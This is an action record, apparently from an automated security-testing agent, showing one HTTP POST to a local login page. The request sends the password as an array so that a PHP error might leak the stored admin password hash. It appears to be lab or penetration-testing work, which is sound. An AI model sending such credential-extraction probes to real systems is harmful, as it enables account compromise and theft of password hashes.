# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, if response \u003e536B contains PHP TypeError/Warning with hash value, we can extract the stored password hash","directly_call_identifier":"test_password_array_error","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"username=admin\u0026password[]=x","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8080/login.php"}}
```

